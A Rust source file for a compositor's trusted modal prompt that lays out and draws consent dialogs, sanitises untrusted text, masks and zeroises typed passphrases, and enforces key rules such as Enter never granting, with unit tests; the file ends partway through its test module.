// SPDX-License-Identifier: AGPL-3.0-only
//! One modal prompt: what it says, its buttons, and how it is laid out and
//! drawn (COMP-10 §3, §5). Pure. No state, no renderer, no seat, so every rule
//! here is tested without a compositor.
//!
//! Trusted text is `&'static str`. The type is the guarantee: only a string
//! compiled into abyss can reach the trusted position, so runtime text (a
//! widget name, a command) can only go into the untrusted block. There it is
//! sanitised, clamped and drawn in its own frame (§3.2).
//!
//! Two narrower kinds of runtime text exist, and each has its own place:
//!
//! - **Facts** (§3.2): values the compositor holds about a request, such as
//!   the principal, the window title or the task statement. Each sits after
//!   a compiled-in label, on one sanitised, clamped line, so it can never be
//!   a heading, a warning or a button.
//! - **The personal secret** (§2): passed to [`rasterize`] at draw time and
//!   never stored in a [`Modal`], drawn in its own fixed frame at the top.
//!
//! A prompt can also take one line of typed text ([`Modal::with_entry`]),
//! for setting the secret. What is typed is held as [`Typed`], whose `Debug`
//! never shows it: human input is never logged by content.

use ec_style_tokens::accent;
use smithay::input::keyboard::Keysym;

use crate::render::{
    glyphs::{
        sans::{self, Weight},
        ADVANCE, CELL_H as GLYPH_H, LINE_H,
    },
    text::{self, Canvas, Raster, Rgba},
};

/// The trusted surfaces' colours. Exactly two palettes, both compiled in, and
/// no way to build a third: §5 allows the owner's colour scheme to choose
/// between them (ADR 0084) and nothing else. A user theme's colours never reach
/// this file. STYLE.md's grounds and hairlines: translucent tokens are
/// pre-composited over the ground. The panel body is the one exception
/// (ADR 0128): it is glass, a fixed tint over a blur floor that no client or
/// config can lower, and every text colour that sits directly on it holds
/// 4.5:1 against the worst-case ground (`text_reads_on_worst_case_glass`).
/// Everything else on the panel (frames, wells, buttons) stays pre-composited
/// and opaque.
#[derive(Debug)]
pub struct Colors {
    pub(super) panel: Rgba,
    /// How much of the glass body is this palette's ground, the rest being the
    /// blurred scene behind it (never below the blur floor's
    /// `PROMPT_MIN_TINT_ALPHA`). Chosen per palette as the smallest value at
    /// which every text colour on the body reads 4.5:1 over every backdrop the
    /// scrim leaves (`text_reads_on_worst_case_glass`).
    glass_alpha: f32,
    /// The panel's hairline: ink at .14 over the ground.
    pub(super) edge: Rgba,
    pub(super) heading: Rgba,
    pub(super) body: Rgba,
    /// A fact's value: what the human must read, so stronger than the body.
    pub(super) value: Rgba,
    /// Fact labels: quieter than the value beside them.
    pub(super) label: Rgba,
    /// The warning line. A different hue from everything else, so an altered
    /// widget does not read like routine text (§3.2, habituation). Also an
    /// irreversible request's edge, twice as heavy, so habituation on routine
    /// prompts does not carry over.
    pub(super) warn: Rgba,
    /// The built-in accent, never the user's: the armed control.
    pub(super) gold: Rgba,
    /// The entry field's caret. The accent where it reads on the well; the
    /// accent's text tint where it would not.
    caret: Rgba,
    /// The personal secret's frame: the neutral button inset, a gold rim and
    /// the accent's text tint. No gold ground anywhere on a trusted surface
    /// (STYLE.md): the gold rim and text make it the anchor.
    pub(super) phrase_ground: Rgba,
    pub(super) phrase_rim: Rgba,
    pub(super) phrase_text: Rgba,
    /// The untrusted block sits on a ground a step off the panel with its own
    /// dim rim and neutral grey text, so it cannot pass for the panel around it.
    well: Rgba,
    well_edge: Rgba,
    well_text: Rgba,
    /// The secret-entry field's rim while it takes the keyboard.
    pub(super) entry_edge: Rgba,
    /// Buttons: glass lozenges, a step clearer when focused (STYLE.md, "the
    /// focused chip"), gold on the label only.
    btn: Rgba,
    btn_line: Rgba,
    pub(super) btn_focus: Rgba,
    btn_focus_line: Rgba,
}

impl Colors {
    /// The glass body's tint: the panel ground at the blur floor's minimum
    /// alpha. Fixed per palette; never themeable (COMP-10 §5).
    pub(super) fn glass_tint(&self) -> Rgba {
        [self.panel[0], self.panel[1], self.panel[2], self.glass_alpha]
    }

    /// The panel ground as it can look on screen over a blurred backdrop of
    /// luma `backdrop`: the tint composited over it. Blur only averages, so
    /// the extremes of the range bound every scene.
    #[cfg(test)]
    fn glass_ground_over(&self, backdrop: f32) -> Rgba {
        let a = self.glass_alpha;
        let m = |c: f32| c * a + backdrop * (1.0 - a);
        [m(self.panel[0]), m(self.panel[1]), m(self.panel[2]), 1.0]
    }
}

/// `from` moved `t` of the way to `to`, for tints of the built-in accent.
const fn mix(from: Rgba, to: Rgba, t: f32) -> Rgba {
    [
        from[0] + (to[0] - from[0]) * t,
        from[1] + (to[1] - from[1]) * t,
        from[2] + (to[2] - from[2]) * t,
        1.0,
    ]
}

/// Compiled in: trusted UI takes no user-supplied colour (COMP-10 §5).
const GOLD: Rgba = accent::rgba(accent::FILL, 1.0);
const GOLD_TEXT: Rgba = accent::rgba(accent::TEXT, 1.0);
const GOLD_ON_LIGHT: Rgba = accent::rgba(accent::TEXT_ON_LIGHT, 1.0);
const DARK_INSET: Rgba = [0.118, 0.110, 0.090, 1.0];
const DARK_WELL: Rgba = [0.035, 0.031, 0.024, 1.0];
const LIGHT_INSET: Rgba = [0.980, 0.975, 0.960, 1.0];

pub const DARK: Colors = Colors {
    panel: [0.071, 0.063, 0.043, 1.0],
    glass_alpha: 0.64,
    edge: [0.200, 0.195, 0.177, 1.0],
    heading: [1.0, 1.0, 1.0, 1.0],
    body: [1.0, 1.0, 1.0, 0.74],
    value: [1.0, 1.0, 1.0, 0.92],
    label: [1.0, 1.0, 1.0, 0.62],
    warn: [1.0, 0.48, 0.35, 1.0],
    gold: GOLD,
    caret: GOLD,
    phrase_ground: DARK_INSET,
    phrase_rim: mix(DARK_INSET, GOLD, 0.25),
    phrase_text: GOLD_TEXT,
    well: DARK_WELL,
    well_edge: [0.110, 0.106, 0.098, 1.0],
    well_text: [0.80, 0.78, 0.75, 1.0],
    entry_edge: mix(DARK_WELL, GOLD, 0.48),
    btn: [0.118, 0.110, 0.090, 1.0],
    btn_line: [0.180, 0.175, 0.157, 1.0],
    btn_focus: [0.180, 0.175, 0.157, 1.0],
    btn_focus_line: [0.310, 0.300, 0.280, 1.0],
};

/// STYLE.md "Light". Ink is #1a1610; every text colour holds 4.5:1 on its ground
/// (`light_text_reads`), which is why label and warn are stronger than their
/// dark twins and why the gold text is the deeper tint.
pub const LIGHT: Colors = Colors {
    panel: [0.957, 0.945, 0.918, 1.0],
    glass_alpha: 0.8,
    edge: [0.837, 0.825, 0.798, 1.0],
    heading: [0.102, 0.086, 0.063, 1.0],
    body: [0.102, 0.086, 0.063, 0.88],
    value: [0.102, 0.086, 0.063, 0.94],
    label: [0.102, 0.086, 0.063, 0.95],
    warn: [0.360, 0.070, 0.030, 1.0],
    gold: GOLD,
    caret: GOLD_ON_LIGHT,
    phrase_ground: LIGHT_INSET,
    phrase_rim: mix(LIGHT_INSET, GOLD, 0.5),
    phrase_text: GOLD_ON_LIGHT,
    well: [0.902, 0.882, 0.839, 1.0],
    well_edge: [0.792, 0.776, 0.745, 1.0],
    well_text: [0.29, 0.27, 0.24, 1.0],
    entry_edge: mix(GOLD_ON_LIGHT, GOLD, 0.25),
    btn: [0.980, 0.975, 0.960, 1.0],
    btn_line: [0.800, 0.790, 0.760, 1.0],
    btn_focus: [1.0, 1.0, 1.0, 1.0],
    btn_focus_line: [0.550, 0.530, 0.490, 1.0],
};

/// Corner radii: the panel, then the frames inside it (concentric enough at
/// this padding), then pills.
pub(super) const PANEL_R: usize = 22;
pub(super) const FRAME_R: usize = 14;
/// How much of a frame, well or field on the glass body is its own ground
/// (ADR 0128): a tinted pane over the blur, never a clear hole in it.
pub(super) const CELL_ALPHA: f32 = 0.55;
/// The hairline of such a cell: the palette's ink, faint.
const CELL_LINE_ALPHA: f32 = 0.12;
pub(super) const PILL: usize = usize::MAX;

/// Text columns. Fixed: the caller has no say in the panel's width.
pub const COLS: usize = 60;
pub(super) const PAD: usize = 24;
pub(super) const BORDER: usize = 2;
const GAP: usize = 12;
pub(super) const WELL_PAD: usize = 10;
const BTN_PAD: usize = 16;
const BTN_H: usize = GLYPH_H + 18;
const BTN_GAP: usize = 8;
/// Lines of untrusted text kept. The rest is dropped, and says so.
pub const MAX_UNTRUSTED_LINES: usize = 8;

/// COMP-10 §2: with no personal secret set, every prompt says anti-spoofing
/// is unconfigured, and how to set one: the `agent-attention` chord opens
/// entry while none is set (`phrase.rs`), and it is reserved, so the text
/// cannot go stale with the user's binds.
pub(super) const UNSPOOFED: &str = "Anti-spoofing off. Press Super+Space to set a secret.";
/// The consent prompt's five answers (§3.2) are the most any prompt has.
const MAX_BUTTONS: usize = 5;
/// Fact lines kept. The emergency panel's agent page is the longest: who,
/// what, its grants and the last 20 actions (COMP-10 §3.3).
pub const MAX_FACTS: usize = 32;
/// The widest label a fact may have, so the value always has room.
const MAX_LABEL: usize = 16;

/// What pressing a button means, as far as the prompt itself is concerned.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Role {
    /// Changes nothing, for example "Not now". Every prompt has exactly one.
    /// It holds the default focus and is what Escape and the timeout pick.
    Safe,
    /// Grants something. Enter never activates it (COMP-10 §3.2, §3.11).
    Grant,
    /// Anything else, for example Revert or Remove.
    Other,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Button {
    pub label: &'static str,
    pub role: Role,
}

/// Text the human typed into a prompt. Its `Debug` says only how long it is.
#[derive(Clone, Default, PartialEq, Eq)]
pub struct Typed(String);

impl Typed {
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

impl Drop for Typed {
    // A passphrase is typed here too (`broker.rs`): wipe it on the way out.
    fn drop(&mut self) {
        zeroize::Zeroize::zeroize(&mut self.0);
    }
}

impl std::fmt::Debug for Typed {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "Typed(<{} chars>)", self.0.chars().count())
    }
}

/// A one-line text field.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Entry {
    text: Typed,
    max: usize,
    /// Drawn as one dot per character: a passphrase is never on screen.
    masked: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Modal {
    /// Opaque to the prompt. The owner maps it back to what was asked.
    pub token: u64,
    heading: &'static str,
    warning: Option<&'static str>,
    body: &'static str,
    /// Labelled single-line facts, sanitised and clamped by `with_facts`.
    facts: Vec<(&'static str, String)>,
    /// Trusted caption over the untrusted block.
    well_label: &'static str,
    /// Sanitised, wrapped and clamped at construction.
    untrusted: Vec<String>,
    buttons: Vec<Button>,
    /// Drawn with the irreversible accent (§3.2).
    accent: bool,
    entry: Option<Entry>,
    /// Enter with something typed picks the first `Other` button (§3.14).
    submit_on_enter: bool,
}

/// Why a prompt could not be built. A malformed prompt is refused rather than
/// drawn with a guessed default.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Invalid {
    /// Not exactly one `Safe` button.
    Safe,
    /// No buttons, or more than [`MAX_BUTTONS`].
    Buttons,
    /// A fact that must be shown whole did not fit.
    TooLong,
}

impl Modal {
    pub fn new(
        token: u64,
        heading: &'static str,
        warning: Option<&'static str>,
        body: &'static str,
        well_label: &'static str,
        untrusted: &str,
        buttons: Vec<Button>,
    ) -> Result<Modal, Invalid> {
        if buttons.is_empty() || buttons.len() > MAX_BUTTONS {
            return Err(Invalid::Buttons);
        }
        if buttons.iter().filter(|b| b.role == Role::Safe).count() != 1 {
            return Err(Invalid::Safe);
        }
        Ok(Modal {
            token,
            heading,
            warning,
            body,
            facts: Vec::new(),
            well_label,
            untrusted: if untrusted.is_empty() {
                Vec::new()
            } else {
                clamp_untrusted(untrusted)
            },
            buttons,
            accent: false,
            entry: None,
            submit_on_enter: false,
        })
    }

    /// Add labelled facts, in order. Each value is reduced to one sanitised
    /// line and cut to the space after its label; a cut ends in `...`.
    /// Facts past [`MAX_FACTS`] are dropped.
    pub fn with_facts(mut self, facts: &[(&'static str, &str)]) -> Modal {
        for &(label, value) in facts.iter().take(MAX_FACTS.saturating_sub(self.facts.len())) {
            let label = &label[..label.len().min(MAX_LABEL)];
            let room = COLS - MAX_LABEL - 1;
            let mut v = text::sanitize_line(value);
            if v.chars().count() > room {
                v = v.chars().take(room - 3).collect::<String>() + "...";
            }
            if v.is_empty() {
                v = "(none)".into();
            }
            self.facts.push((label, v));
        }
        self
    }

    /// Add one fact that must be shown whole, such as the exact scope a
    /// grant would carry (§3.2): wrapped onto as many lines as it needs, the
    /// label on the first. If it needs more than `max_lines`, or would push
    /// the facts past [`MAX_FACTS`], the prompt is refused rather than drawn
    /// with part of it missing.
    pub fn with_whole_fact(
        mut self,
        label: &'static str,
        value: &str,
        max_lines: usize,
    ) -> Result<Modal, Invalid> {
        let label = &label[..label.len().min(MAX_LABEL)];
        let room = COLS - MAX_LABEL - 1;
        let v = text::sanitize_line(value);
        if v.chars().count() >= text::MAX_CHARS {
            return Err(Invalid::TooLong);
        }
        // Hard wrap at the column, so no character is lost to word wrapping.
        let chars: Vec<char> = v.chars().collect();
        let mut lines: Vec<String> = chars.chunks(room).map(|c| c.iter().collect()).collect();
        if lines.is_empty() {
            lines.push("(none)".into());
        }
        if lines.len() > max_lines || self.facts.len() + lines.len() > MAX_FACTS {
            return Err(Invalid::TooLong);
        }
        for (i, line) in lines.into_iter().enumerate() {
            self.facts.push((if i == 0 { label } else { "" }, line));
        }
        Ok(self)
    }

    /// Draw with the irreversible accent.
    pub fn irreversible(mut self) -> Modal {
        self.accent = true;
        self
    }

    /// Give the prompt one line of typed text, at most `max` characters.
    pub fn with_entry(mut self, max: usize) -> Modal {
        let max = max.clamp(1, COLS);
        self.entry = Some(Entry {
            // Room for all of it up front, so typing never reallocates and
            // leaves a copy of the start behind in freed memory.
            text: Typed(String::with_capacity(max)),
            max,
            masked: false,
        });
        self
    }

    /// [`Modal::with_entry`], drawn masked: for a passphrase.
    pub fn with_secret_entry(self, max: usize) -> Modal {
        let mut m = self.with_entry(max);
        if let Some(e) = m.entry.as_mut() {
            e.masked = true;
        }
        m
    }

    /// Enter submits once something is typed, until Tab is pressed: the polkit
    /// prompt (§3.14), where the typed password is the human's intent. With an
    /// empty field, or after a Tab, Enter keeps the focus rule, so a reflexive
    /// one lands on the safe button and so does one aimed at it. Never picks a
    /// `Grant`.
    pub fn submit_on_enter(mut self) -> Modal {
        self.submit_on_enter = true;
        self
    }

    /// What has been typed, if the prompt takes text.
    pub fn typed(&self) -> Option<&Typed> {
        self.entry.as_ref().map(|e| &e.text)
    }

    pub fn takes_text(&self) -> bool {
        self.entry.is_some()
    }

    pub fn buttons(&self) -> &[Button] {
        &self.buttons
    }

    /// Index of the one `Safe` button. `new` guarantees there is one.
    pub fn safe(&self) -> usize {
        self.buttons
            .iter()
            .position(|b| b.role == Role::Safe)
            .unwrap_or(0)
    }

    pub fn facts(&self) -> &[(&'static str, String)] {
        &self.facts
    }

    pub fn heading(&self) -> &'static str {
        self.heading
    }

    pub fn untrusted(&self) -> &[String] {
        &self.untrusted
    }

    /// Whether the untrusted text was longer than the well shows.
    pub fn is_cut(&self) -> bool {
        self.untrusted.last().is_some_and(|l| l == CUT)
    }
}

const CUT: &str = "[... cut: longer than shown]";

/// §3.2 treatment for text the compositor did not write: control characters
/// stripped, no markup, hard length and line clamp. A cut is marked, so the
/// human knows there is more than they can see.
fn clamp_untrusted(input: &str) -> Vec<String> {
    let clean = text::sanitize(input);
    let mut lines = text::wrap(&clean, COLS);
    let cut = lines.len() > MAX_UNTRUSTED_LINES || clean.len() >= text::MAX_CHARS;
    lines.truncate(MAX_UNTRUSTED_LINES);
    if cut {
        if lines.len() == MAX_UNTRUSTED_LINES {
            lines.pop();
        }
        lines.push(CUT.into());
    }
    if lines.is_empty() {
        lines.push("(empty)".into());
    }
    lines
}

/// A key while a prompt holds the seat.
#[derive(Clone, Copy, PartialEq, Eq)]
pub enum Key {
    Next,
    Prev,
    /// Activate the focused button, whatever it is.
    Activate,
    /// Enter: activate the focused button unless it grants.
    Enter,
    /// Pick the `Safe` button.
    Escape,
    /// A printable character, only while the prompt takes text.
    Char(char),
    Backspace,
    /// Swallowed. The prompt owns the keyboard, so nothing bound elsewhere
    /// may fire under it.
    Ignored,
}

impl std::fmt::Debug for Key {
    /// Never the character itself: human input is not logged by content.
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Key::Next => f.write_str("Next"),
            Key::Prev => f.write_str("Prev"),
            Key::Activate => f.write_str("Activate"),
            Key::Enter => f.write_str("Enter"),
            Key::Escape => f.write_str("Escape"),
            Key::Char(_) => f.write_str("Char(_)"),
            Key::Backspace => f.write_str("Backspace"),
            Key::Ignored => f.write_str("Ignored"),
        }
    }
}

/// `typing` is whether the prompt takes text: then space types a space
/// rather than activating, and only Tab moves the focus.
pub fn key(sym: Keysym, typing: bool) -> Key {
    if typing {
        return match sym {
            Keysym::Tab => Key::Next,
            Keysym::ISO_Left_Tab => Key::Prev,
            Keysym::Return | Keysym::KP_Enter => Key::Enter,
            Keysym::Escape => Key::Escape,
            Keysym::BackSpace => Key::Backspace,
            // The panel's font is printable ASCII; nothing else is typed.
            _ => match sym.key_char() {
                Some(c) if (' '..='~').contains(&c) => Key::Char(c),
                _ => Key::Ignored,
            },
        };
    }
    match sym {
        Keysym::Tab | Keysym::Right | Keysym::Down => Key::Next,
        Keysym::ISO_Left_Tab | Keysym::Left | Keysym::Up => Key::Prev,
        Keysym::space => Key::Activate,
        Keysym::Return | Keysym::KP_Enter => Key::Enter,
        Keysym::Escape => Key::Escape,
        _ => Key::Ignored,
    }
}

/// What a key does to a prompt whose focus is `focus`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Outcome {
    Focus(usize),
    Choose(usize),
    /// The typed text changed.
    Edited,
    Nothing,
}

pub fn apply(modal: &mut Modal, focus: usize, k: Key) -> Outcome {
    let n = modal.buttons.len();
    match k {
        Key::Char(c) => match modal.entry.as_mut() {
            Some(e) if e.text.0.chars().count() < e.max => {
                e.text.0.push(c);
                Outcome::Edited
            }
            _ => Outcome::Nothing,
        },
        Key::Backspace => match modal.entry.as_mut().and_then(|e| e.text.0.pop()) {
            Some(_) => Outcome::Edited,
            None => Outcome::Nothing,
        },
        Key::Next => {
            modal.submit_on_enter = false;
            Outcome::Focus((focus + 1) % n)
        }
        Key::Prev => {
            modal.submit_on_enter = false;
            Outcome::Focus((focus + n - 1) % n)
        }
        Key::Activate => Outcome::Choose(focus),
        Key::Enter if modal.submit_on_enter && modal.typed().is_some_and(|t| !t.as_str().is_empty()) => {
            match modal.buttons.iter().position(|b| b.role == Role::Other) {
                Some(i) => Outcome::Choose(i),
                None => Outcome::Nothing,
            }
        }
        Key::Enter if modal.buttons[focus].role == Role::Grant => Outcome::Nothing,
        Key::Enter => Outcome::Choose(focus),
        Key::Escape => Outcome::Choose(modal.safe()),
        Key::Ignored => Outcome::Nothing,
    }
}

/// Where everything goes, panel-local and logical.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Layout {
    pub w: usize,
    pub h: usize,
    body: Vec<String>,
    warning: Vec<String>,
    heading_y: usize,
    facts_y: usize,
    well_y: usize,
    well_h: usize,
    entry_y: usize,
    /// `(x, y, w, h)` of each button.
    pub buttons: Vec<(usize, usize, usize, usize)>,
}

/// Taller than the entry field, on its own gold-tinted ground: the personal
/// secret is the anti-spoofing anchor and must not read as one more box.
pub(super) const PHRASE_H: usize = LINE_H + 14;
const ENTRY_H: usize = LINE_H + 12;

fn block_h(rows: usize) -> usize {
    rows * LINE_H
}

pub fn layout(modal: &Modal) -> Layout {
    let text_w = COLS * ADVANCE;
    let w = BORDER + PAD + text_w + PAD + BORDER;
    // Compiled-in prose is Onest, wrapped by measured width. An irreversible
    // prompt's first body line is drawn Medium, so it is wrapped at Medium.
    let warning = modal
        .warning
        .map(|s| text::wrap_sans(s, Weight::Medium, text_w))
        .unwrap_or_default();
    let body = text::wrap_sans(
        modal.body,
        if modal.accent {
            Weight::Medium
        } else {
            Weight::Regular
        },
        text_w,
    );

    // The personal secret's frame, always first, then the heading.
    let mut y = BORDER + PAD + PHRASE_H + GAP;
    let heading_y = y;
    y += LINE_H + GAP;
    if !warning.is_empty() {
        y += block_h(warning.len()) + GAP;
    }
    if !body.is_empty() {
        y += block_h(body.len()) + GAP;
    }
    let facts_y = y;
    if !modal.facts.is_empty() {
        y += block_h(modal.facts.len()) + GAP;
    }
    let has_well = !modal.untrusted.is_empty();
    if has_well || modal.entry.is_some() {
        y += LINE_H;
    }
    let well_y = y;
    let well_h = if has_well {
        WELL_PAD + block_h(modal.untrusted.len()) + WELL_PAD
    } else {
        0
    };
    if has_well {
        y += well_h + GAP;
    }
    let entry_y = y;
    if modal.entry.is_some() {
        y += ENTRY_H + GAP;
    }

    // Buttons in the order given, wrapped onto a new row when the next one
    // would not fit, each row filling the panel's width in equal shares (or,
    // where a label is too long for that, its own width plus an equal share
    // of what is left).
    let inner = w - 2 * (BORDER + PAD);
    let widths: Vec<usize> = modal
        .buttons
        .iter()
        .map(|b| sans::width(b.label, Weight::Medium) + BTN_PAD * 2)
        .collect();
    let mut rows: Vec<Vec<usize>> = vec![Vec::new()];
    let mut used = 0;
    for (i, &bw) in widths.iter().enumerate() {
        let need = if used == 0 { bw } else { used + BTN_GAP + bw };
        if need > inner && used > 0 {
            rows.push(Vec::new());
            used = bw;
        } else {
            used = need;
        }
        if let Some(row) = rows.last_mut() {
            row.push(i);
        }
    }
    let mut buttons = vec![(0, 0, 0, 0); widths.len()];
    for row in &rows {
        let room = inner.saturating_sub(BTN_GAP * row.len().saturating_sub(1));
        let share = room / row.len().max(1);
        let equal = row.iter().all(|&i| widths[i] <= share);
        let natural: usize = row.iter().map(|&i| widths[i]).sum();
        let extra = room.saturating_sub(natural) / row.len().max(1);
        let mut x = BORDER + PAD;
        for &i in row {
            let bw = if equal {
                share
            } else {
                (widths[i] + extra).min(inner)
            };
            buttons[i] = (x, y, bw, BTN_H);
            x += bw + BTN_GAP;
        }
        y += BTN_H + BTN_GAP;
    }
    y += PAD + BORDER - BTN_GAP;
    Layout {
        w,
        h: y,
        body,
        warning,
        heading_y,
        facts_y,
        well_y,
        well_h,
        entry_y,
        buttons,
    }
}

/// The button under a panel-local logical point, if any.
pub fn hit(layout: &Layout, x: i32, y: i32) -> Option<usize> {
    let (x, y) = (usize::try_from(x).ok()?, usize::try_from(y).ok()?);
    layout
        .buttons
        .iter()
        .position(|&(bx, by, bw, bh)| x >= bx && x < bx + bw && y >= by && y < by + bh)
}

/// Draw the panel at `scale` device pixels per logical pixel. `phrase` is
/// the personal secret, `None` when none is set (COMP-10 §2): it is drawn in
/// its fixed frame at the top, verbatim, or the unconfigured warning is.
pub fn rasterize(modal: &Modal, focus: usize, scale: usize, phrase: Option<&str>, p: &Colors) -> Raster {
    rasterize_with(modal, focus, scale, phrase, p, false)
}

/// [`rasterize`], with the panel ground left transparent when `glass` is set
/// (ADR 0128): the compositor draws the tinted blur under it (`prompt_backdrop`)
/// and this buffer carries the rim, the text and the opaque frames, wells and
/// buttons. With `glass` unset the ground is the opaque `panel` colour: the
/// fallback whenever the blur cannot be built, so a failure is never a
/// see-through prompt.
pub fn rasterize_with(
    modal: &Modal,
    focus: usize,
    scale: usize,
    phrase: Option<&str>,
    p: &Colors,
    glass: bool,
) -> Raster {
    let l = layout(modal);
    let rim = if modal.accent { (2, p.warn) } else { (1, p.edge) };
    let mut c = Canvas::new(l.w, l.h);
    let ground = if glass { [0.0; 4] } else { p.panel };
    c.round(0, 0, l.w, l.h, PANEL_R, ground, Some(rim));

    let x0 = BORDER + PAD;
    let ww = COLS * ADVANCE;
    // On glass, every frame is a tinted pane; the opaque panel keeps the
    // palette's solid grounds and hairlines.
    let cell = |solid: Rgba| {
        if glass {
            [solid[0], solid[1], solid[2], CELL_ALPHA]
        } else {
            solid
        }
    };
    let cell_line = |solid: Rgba| {
        if glass {
            [p.heading[0], p.heading[1], p.heading[2], CELL_LINE_ALPHA]
        } else {
            solid
        }
    };
    let centred = |line: &str, weight| x0 + ww.saturating_sub(sans::width(line, weight)) / 2;
    phrase_frame(&mut c, x0, BORDER + PAD, ww, phrase, cell(p.phrase_ground), p);

    let mut y = l.heading_y;
    c.sans(
        centred(modal.heading, Weight::SemiBold),
        y,
        modal.heading,
        p.heading,
        Weight::SemiBold,
    );
    y += LINE_H + GAP;
    if !l.warning.is_empty() {
        for (i, line) in l.warning.iter().enumerate() {
            c.sans(
                centred(line, Weight::Medium),
                y + i * LINE_H,
                line,
                p.warn,
                Weight::Medium,
            );
        }
        y += block_h(l.warning.len()) + GAP;
    }
    for (i, line) in l.body.iter().enumerate() {
        // An irreversible prompt's first body line is its reversal wording
        // (consent.rs): it carries the warning colour, not just the edge.
        if modal.accent && i == 0 {
            c.sans(
                centred(line, Weight::Medium),
                y + i * LINE_H,
                line,
                p.warn,
                Weight::Medium,
            );
        } else {
            c.sans(
                centred(line, Weight::Regular),
                y + i * LINE_H,
                line,
                p.body,
                Weight::Regular,
            );
        }
    }
    for (i, (label, value)) in modal.facts.iter().enumerate() {
        let fy = l.facts_y + i * LINE_H;
        c.sans(x0, fy, label, p.label, Weight::Regular);
        c.text(x0 + (MAX_LABEL + 1) * ADVANCE, fy, value, p.value, false);
    }
    if !modal.untrusted.is_empty() || modal.entry.is_some() {
        c.sans(x0, l.well_y - LINE_H, modal.well_label, p.label, Weight::Regular);
    }
    if !modal.untrusted.is_empty() {
        c.round(
            x0 - WELL_PAD,
            l.well_y,
            ww + WELL_PAD * 2,
            l.well_h,
            FRAME_R,
            cell(p.well),
            Some((1, cell_line(p.well_edge))),
        );
        for (i, line) in modal.untrusted.iter().enumerate() {
            c.text(x0, l.well_y + WELL_PAD + i * LINE_H, line, p.well_text, false);
        }
    }
    if let Some(e) = &modal.entry {
        c.round(
            x0 - WELL_PAD,
            l.entry_y,
            ww + WELL_PAD * 2,
            ENTRY_H,
            FRAME_R,
            cell(p.well),
            Some((1, p.entry_edge)),
        );
        let ty = l.entry_y + (ENTRY_H - GLYPH_H) / 2;
        let n = e.text.as_str().chars().count();
        if e.masked {
            c.text(x0, ty, &"*".repeat(n), p.heading, false);
        } else {
            c.text(x0, ty, e.text.as_str(), p.heading, false);
        }
        // The caret: a bar after the last character.
        let cx = x0 + n * ADVANCE;
        c.fill(cx, ty + 1, 2, GLYPH_H - 2, p.caret);
    }

    for (i, (b, &(bx, by, bw, bh))) in modal.buttons.iter().zip(&l.buttons).enumerate() {
        // Centred in the pill, which is sized for the Medium label, so a
        // focus change never moves the text by more than the weight's width.
        let ty = by + (bh - GLYPH_H) / 2 + 1;
        // On the glass panel a button is a lens (ADR 0128): the compositor
        // draws it under this buffer, so only its ring, a faint lift on the
        // focused one, and the label are drawn here. The label is Onest,
        // centred in a pill sized for the Medium weight.
        let (fill, fill_focus) = if glass {
            ([0.0; 4], [p.btn_focus[0], p.btn_focus[1], p.btn_focus[2], 0.28])
        } else {
            (p.btn, p.btn_focus)
        };
        let (weight, fill, line, ink) = if i == focus {
            (Weight::Medium, fill_focus, p.btn_focus_line, p.phrase_text)
        } else {
            (Weight::Regular, fill, p.btn_line, p.value)
        };
        c.round(bx, by, bw, bh, PILL, fill, Some((1, line)));
        c.sans(
            bx + (bw - sans::width(b.label, weight)) / 2,
            ty,
            b.label,
            ink,
            weight,
        );
    }
    c.into_raster(scale.max(1))
}

/// The personal secret's frame at `(x0, y)` around a `ww`-wide text column:
/// the secret verbatim, or the unconfigured notice. Shared with the commit
/// slot card, so the anchor looks the same on every trusted surface.
pub(super) fn phrase_frame(
    c: &mut Canvas,
    x0: usize,
    y: usize,
    ww: usize,
    phrase: Option<&str>,
    ground: Rgba,
    p: &Colors,
) {
    c.round(
        x0 - WELL_PAD,
        y,
        ww + WELL_PAD * 2,
        PHRASE_H,
        FRAME_R,
        ground,
        Some((1, p.phrase_rim)),
    );
    let py = y + (PHRASE_H - GLYPH_H) / 2 + 1;
    let (line, ink, medium) = match phrase {
        Some(words) => (words, p.phrase_text, true),
        None => (UNSPOOFED, p.warn, false),
    };
    let x = x0 + ww.saturating_sub(line.chars().count() * ADVANCE) / 2;
    c.text(x, py, line, ink, medium);
}

#[cfg(test)]
mod tests {
    use super::*;

    fn buttons() -> Vec<Button> {
        vec![
            Button {
                label: "Revert",
                role: Role::Other,
            },
            Button {
                label: "Not now",
                role: Role::Safe,
            },
            Button {
                label: "Accept",
                role: Role::Grant,
            },
        ]
    }

    fn key_(sym: Keysym) -> Key {
        key(sym, false)
    }

    fn modal(untrusted: &str) -> Modal {
        Modal::new(
            7,
            "Command approval",
            Some("Warning"),
            "Body",
            "Command:",
            untrusted,
            buttons(),
        )
        .unwrap()
    }

    #[test]
    fn a_prompt_needs_exactly_one_safe_button() {
        let none = vec![Button {
            label: "Accept",
            role: Role::Grant,
        }];
        assert_eq!(Modal::new(0, "", None, "", "", "", none), Err(Invalid::Safe));
        let two = vec![
            Button {
                label: "A",
                role: Role::Safe,
            },
            Button {
                label: "B",
                role: Role::Safe,
            },
        ];
        assert_eq!(Modal::new(0, "", None, "", "", "", two), Err(Invalid::Safe));
        assert_eq!(Modal::new(0, "", None, "", "", "", vec![]), Err(Invalid::Buttons));
    }

    #[test]
    fn escape_picks_the_safe_button_from_anywhere() {
        let mut m = modal("x");
        for focus in 0..3 {
            assert_eq!(apply(&mut m, focus, Key::Escape), Outcome::Choose(1));
        }
    }

    #[test]
    fn enter_never_grants() {
        let mut m = modal("x");
        assert_eq!(apply(&mut m, 2, key_(Keysym::Return)), Outcome::Nothing);
        assert_eq!(apply(&mut m, 2, key_(Keysym::KP_Enter)), Outcome::Nothing);
        assert_eq!(apply(&mut m, 1, key_(Keysym::Return)), Outcome::Choose(1));
        assert_eq!(apply(&mut m, 0, key_(Keysym::Return)), Outcome::Choose(0));
        // A deliberate Space on a focused Grant is the keyboard path to it.
        assert_eq!(apply(&mut m, 2, key_(Keysym::space)), Outcome::Choose(2));
    }

